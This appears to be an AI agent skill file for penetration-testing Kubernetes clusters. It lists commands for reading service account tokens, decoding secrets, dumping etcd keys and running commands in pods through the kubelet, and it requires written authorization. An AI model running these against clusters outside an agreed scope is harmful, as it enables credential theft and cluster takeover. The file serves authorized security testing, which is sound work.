---
name: kubernetes-cluster-enumeration
description: >
  Enumerate Kubernetes clusters including API server discovery, kubectl resource enumeration
  (pods, services, secrets, configmaps, RBAC), service account token extraction, etcd access
  testing, dashboard discovery, and kubeletctl usage. Use when enumerating Kubernetes clusters
  or testing K8s RBAC.
---

# Kubernetes Cluster Enumeration

## Purpose

Systematically discover and enumerate Kubernetes cluster components, RBAC configurations,
secrets, and services to identify misconfigurations, overly permissive roles, exposed
dashboards, and sensitive data that could lead to cluster compromise or lateral movement.

## Prerequisites

- **Tools**: kubectl, kubeletctl, etcdctl, curl, nmap, kube-hunter, kubeaudit
- **Access**: Network access to K8s API server or internal pod access; optionally a kubeconfig or service account token
- **Scope**: Written authorization to test the target Kubernetes cluster
- **Configuration**: kubeconfig set up or API server endpoint identified

## Core Workflow

### Phase 1 - API Server Discovery and Fingerprinting

1. Discover Kubernetes API servers via network scanning:
   ```bash
   nmap -sS -p 443,6443,8443,8080,10250,10255,2379 TARGET_RANGE --open -oG k8s-ports.txt
   ```

2. If inside a pod, discover API server from environment:
   ```bash
   echo $KUBERNETES_SERVICE_HOST:$KUBERNETES_SERVICE_PORT
   cat /var/run/secrets/kubernetes.io/serviceaccount/token
   cat /var/run/secrets/kubernetes.io/serviceaccount/ca.crt
   cat /var/run/secrets/kubernetes.io/serviceaccount/namespace
   ```

3. Fingerprint the API server:
   ```bash
   curl -sk https://API_SERVER:6443/version
   curl -sk https://API_SERVER:6443/api
   curl -sk https://API_SERVER:6443/apis
   ```

4. Test unauthenticated API access:
   ```bash
   curl -sk https://API_SERVER:6443/api/v1/namespaces
   curl -sk https://API_SERVER:6443/api/v1/pods
   curl -sk https://API_SERVER:6443/api/v1/secrets
   curl -sk https://API_SERVER:6443/healthz
   curl -sk https://API_SERVER:6443/openapi/v2
   ```

5. Test access with discovered service account token:
   ```bash
   TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
   curl -sk -H "Authorization: Bearer $TOKEN" https://API_SERVER:6443/api/v1/namespaces
   ```

### Phase 2 - Namespace and Resource Enumeration

1. List all namespaces:
   ```bash
   kubectl get namespaces
   kubectl get ns -o jsonpath='{.items[*].metadata.name}'
   ```

2. Enumerate pods across namespaces:
   ```bash
   kubectl get pods --all-namespaces -o wide
   kubectl get pods -n TARGET_NS -o yaml
   ```

3. Enumerate services and endpoints:
   ```bash
   kubectl get services --all-namespaces -o wide
   kubectl get endpoints --all-namespaces
   kubectl get ingress --all-namespaces
   ```

4. Enumerate deployments, daemonsets, and statefulsets:
   ```bash
   kubectl get deployments --all-namespaces
   kubectl get daemonsets --all-namespaces
   kubectl get statefulsets --all-namespaces
   kubectl get replicasets --all-namespaces
   ```

5. Enumerate jobs and cronjobs:
   ```bash
   kubectl get jobs --all-namespaces
   kubectl get cronjobs --all-namespaces
   ```

6. List all resource types available:
   ```bash
   kubectl api-resources --verbs=list -o name
   kubectl api-versions
   ```

### Phase 3 - Secrets and ConfigMap Enumeration

1. List secrets across namespaces:
   ```bash
   kubectl get secrets --all-namespaces
   kubectl get secrets -n TARGET_NS -o yaml
   ```

2. Decode specific secrets:
   ```bash
   kubectl get secret SECRET_NAME -n TARGET_NS -o jsonpath='{.data}' | \
     python3 -c "import sys,json,base64; d=json.loads(sys.stdin.read()); [print(k+': '+base64.b64decode(v).decode()) for k,v in d.items()]"
   ```

3. Search for high-value secret types:
   ```bash
   kubectl get secrets --all-namespaces -o json | \
     python3 -c "import sys,json; items=json.loads(sys.stdin.read())['items']; [print(i['metadata']['namespace']+'/'+i['metadata']['name']+' type='+i['type']) for i in items]"
   ```

4. Enumerate configmaps for sensitive data:
   ```bash
   kubectl get configmaps --all-namespaces
   kubectl get configmap CONFIG_NAME -n TARGET_NS -o yaml
   ```

5. Search configmaps for credentials and connection strings:
   ```bash
   kubectl get configmaps --all-namespaces -o json | \
     grep -iE 'password|secret|key|token|connection|database|redis|mongo' || true
   ```

### Phase 4 - RBAC Enumeration

1. List cluster roles and bindings:
   ```bash
   kubectl get clusterroles
   kubectl get clusterrolebindings
   ```

2. List namespace-level roles and bindings:
   ```bash
   kubectl get roles --all-namespaces
   kubectl get rolebindings --all-namespaces
   ```

3. Check current user permissions:
   ```bash
   kubectl auth can-i --list
   kubectl auth can-i --list -n TARGET_NS
   kubectl auth can-i create pods -n TARGET_NS
   kubectl auth can-i get secrets -n TARGET_NS
   kubectl auth can-i '*' '*'
   ```

4. Identify overly permissive roles:
   ```bash
   kubectl get clusterroles -o json | \
     python3 -c "
   import sys,json
   roles=json.loads(sys.stdin.read())['items']
   for r in roles:
     for rule in r.get('rules',[]):
       if '*' in rule.get('verbs',[]) or '*' in rule.get('resources',[]):
         print('OVERPERMISSIVE: '+r['metadata']['name'])
         break"
   ```

5. Enumerate service accounts:
   ```bash
   kubectl get serviceaccounts --all-namespaces
   kubectl get sa -n TARGET_NS -o yaml
   ```

6. Check service account token automount:
   ```bash
   kubectl get pods --all-namespaces -o json | \
     python3 -c "
   import sys,json
   pods=json.loads(sys.stdin.read())['items']
   for p in pods:
     if p['spec'].get('automountServiceAccountToken', True):
       print(p['metadata']['namespace']+'/'+p['metadata']['name']+' sa='+p['spec'].get('serviceAccountName','default'))"
   ```

### Phase 5 - Kubelet and Node Enumeration

1. Enumerate nodes:
   ```bash
   kubectl get nodes -o wide
   kubectl describe nodes
   ```

2. Test kubelet API (read-only port):
   ```bash
   curl -sk https://NODE_IP:10250/pods
   curl -sk http://NODE_IP:10255/pods
   curl -sk https://NODE_IP:10250/runningpods/
   ```

3. Use kubeletctl for deeper enumeration:
   ```bash
   kubeletctl pods -s NODE_IP
   kubeletctl runningpods -s NODE_IP
   kubeletctl scan rce -s NODE_IP
   ```

4. Test kubelet command execution:
   ```bash
   kubeletctl exec "id" -p POD_NAME -c CONTAINER_NAME -s NODE_IP
   ```

5. Extract tokens via kubelet:
   ```bash
   kubeletctl exec "cat /var/run/secrets/kubernetes.io/serviceaccount/token" \
     -p POD_NAME -c CONTAINER_NAME -s NODE_IP
   ```

### Phase 6 - etcd Access Testing

1. Test direct etcd access:
   ```bash
   etcdctl --endpoints=https://ETCD_IP:2379 --insecure-skip-tls-verify \
     --insecure-transport=false get / --prefix --keys-only --limit=50
   ```

2. Attempt unauthenticated etcd access:
   ```bash
   curl -sk https://ETCD_IP:2379/v2/keys/?recursive=true
   curl -sk https://ETCD_IP:2379/version
   ```

3. Extract secrets from etcd:
   ```bash
   etcdctl --endpoints=https://ETCD_IP:2379 --insecure-skip-tls-verify \
     --insecure-transport=false get /registry/secrets --prefix --keys-only
   ```

4. Dump specific keys from etcd:
   ```bash
   etcdctl --endpoints=https://ETCD_IP:2379 --insecure-skip-tls-verify \
     --insecure-transport=false get /registry/secrets/TARGET_NS/SECRET_NAME
   ```

### Phase 7 - Dashboard and Web Interface Discovery

1. Check for Kubernetes Dashboard:
   ```bash
   kubectl get pods --all-namespaces | grep -i dashboard
   kubectl get svc --all-namespaces | grep -i dashboard
   curl -sk https://API_SERVER:6443/api/v1/namespaces/kubernetes-dashboard/services/https:kubernetes-dashboard:/proxy/
   ```

2. Scan for common K8s web interfaces:
   ```bash
   nmap -sS -p 8001,8443,9090,3000,30000-32767 TARGET_IP --open
   ```

3. Check for exposed metrics and monitoring:
   ```bash
   curl -sk https://API_SERVER:6443/metrics
   curl -sk http://NODE_IP:10255/metrics
   curl -sk http://TARGET_IP:9090/api/v1/targets  # Prometheus
   curl -sk http://TARGET_IP:3000/api/health       # Grafana
   ```

4. Run kube-hunter for automated discovery:
   ```bash
   kube-hunter --remote TARGET_IP --log info
   kube-hunter --pod  # If running inside a pod
   ```

## Quick Reference

| Test                      | Command                                                             |
|---------------------------|---------------------------------------------------------------------|
| API server version        | `curl -sk https://API:6443/version`                                 |
| List namespaces           | `kubectl get ns`                                                    |
| All pods                  | `kubectl get pods -A -o wide`                                       |
| All secrets               | `kubectl get secrets -A`                                            |
| My permissions            | `kubectl auth can-i --list`                                         |
| Cluster roles             | `kubectl get clusterroles`                                          |
| Service accounts          | `kubectl get sa -A`                                                 |
| Kubelet pods              | `curl -sk https://NODE:10250/pods`                                  |
| etcd keys                 | `etcdctl get / --prefix --keys-only`                                |
| Dashboard check           | `kubectl get svc -A \| grep dashboard`                              |

## Constraints

- Only enumerate clusters explicitly within the engagement scope
- Do not create, modify, or delete any Kubernetes resources unless specifically authorized
- Do not execute commands inside production pods without explicit approval
- Avoid extracting or storing actual secret values -- confirm access and document the finding
- Be cautious with etcd access as it contains all cluster state
- Report exposed dashboards and anonymous RBAC access immediately
- Never modify RBAC roles, bindings, or service account configurations
- Rate-limit API requests to avoid triggering cluster autoscaling or alerting
- Clean up any test pods or resources created during assessment
